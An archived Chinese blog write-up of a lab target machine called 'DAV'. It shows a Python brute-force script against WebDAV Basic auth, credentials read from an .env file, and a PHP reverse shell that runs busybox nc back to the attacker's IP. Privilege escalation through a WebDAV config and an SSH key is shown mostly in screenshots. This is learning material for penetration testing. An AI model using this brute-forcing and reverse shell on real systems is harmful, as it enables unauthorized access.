---
title: 靶机DAV
author: Rufeii
blog_name: Rufeii
blog_url: https://rufeii.github.io/
source_url: https://rufeii.github.io/2026/03/11/%E9%9D%B6%E6%9C%BADAV
published_at: '2026-03-11'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: 端口扫描 一个80的web服务，还有一个6065的其它服务，后面知道其实是webdav服务，简单来说就是网络文件夹 80端口发现一个子域名：dev.dav.dsz 然后目录扫描没扫除东西 但是这截图证明是和webdav有关，先放在这！
  6065webdav服务，需要http basic认证，直接脚本爆破 然后就是你爆破...
license: 版权归原作者所有
content_hash: sha256:efa5220dea707946462e551c645a9dc82dc3cc329157093c2bc426f8ebdb5375
---

> **原文标题**：靶机DAV
> **作者 / 博客**：Rufeii（[Rufeii](https://rufeii.github.io/)）
> **原文链接**：<https://rufeii.github.io/2026/03/11/%E9%9D%B6%E6%9C%BADAV>
> **发布日期**：2026-03-11 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## userflag(web打点)

端口扫描

![image-20260311185735944](./images/01.webp)

一个80的web服务，还有一个6065的其它服务，后面知道其实是webdav服务，简单来说就是网络文件夹

80端口发现一个子域名：dev.dav.dsz

然后目录扫描没扫除东西

![image-20260311203127559](./images/02.webp)

但是这截图证明是和webdav有关，先放在这！

6065webdav服务，需要http basic认证，直接脚本爆破

```py
import requests
import base64

url = "http://192.168.3.7:6065/"
user = "admin"

password_file = r"C:\Users\MR\Documents\top密码\top1000.txt"

with open(password_file, "r", encoding="utf-8", errors="ignore") as f:
    passwords = f.read().splitlines()

for p in passwords:
    auth = f"{user}:{p}"
    b64 = base64.b64encode(auth.encode()).decode()

    headers = {
        "Authorization": f"Basic {b64}"
    }

    try:
        r = requests.get(
            url,
            headers=headers,
            allow_redirects=False,
            proxies={"http": None, "https": None},
            timeout=5
        )

        print(f"{user}:{p} -> {r.status_code}")

        if r.status_code in [200, 301, 302, 207]:
            print(f"\n[+] SUCCESS FOUND: {user}:{p}")
            break

    except:
        pass
```

然后就是你爆破毕竟是靠运气吗，所以你字典尽量多弄点，网上查查常见的webdav的默认密码啥的！

```tex
[+] SUCCESS FOUND: admin:qwertyuiop
```

然后使用cadaver去连接

```
ls                  # 列出目录
cd folder           # 进入子目录
put localfile.txt   # 上传本地文件到服务器
get remotefile.txt  # 下载服务器文件到本地
delete remotefile.txt # 删除服务器文件
mkdir newfolder     # 新建目录
quit                # 退出连接
```

然后下面拿到两个关键信息

```
dav:/projects/webapp-api/> cat .env.example
DB_HOST=127.0.0.1
DB_USER=dev_user
DB_PASS=P@ssw0rd2026!
AWS_ACCESS_KEY=AKIAIOSFODNN7EXAMPLE
```

这里有个密码可以尝试ssh密码复用啥的，但是dev_user不行

test文件

```php
<?php phpinfo(); ?>
```

想着是php文件访问一些发现不解析（这里正常思路就是还要尝试一下其它文件和webdav下的其它目录能不能解析）但是都不行

这里其实就应该将整合起来看，前面那个子域名不也是webdav目录吗（这里打的时候考虑的是通过80端口去文件包含）

![image-20260311204555095](./images/03.webp)

直接覆盖test，写反弹shell就好了

```
<?php
exec("busybox nc 192.168.3.6 6666 -e /bin/sh");
?>
```

## rootflag(提权)

拿到shell之后就开始乱搞，直接linpeas扫一遍，反正无效的操作搞了好久

密码复用ssh连接user

![image-20260311210041195](./images/04.webp)

提权到user再去root

![image-20260311210119164](./images/05.webp)

这个webdav网上没有提权思路，得看它具体命令可以怎么用，其实就是关于搭建webdav服务器的命令。

通过配置文件提权，使用-c参数指定按照配置文件启动webdav，先去看看/etc/webdav/config.yaml

![image-20260311213446520](./images/06.webp)

我们创建一个类型的文件把端口和目录改下

![image-20260311213559700](./images/07.webp)

然后访问

![image-20260311213823119](./images/08.webp)

写入公钥

![image-20260311221745110](./images/09.webp)

然后免密连接

![image-20260311221824324](./images/10.webp)
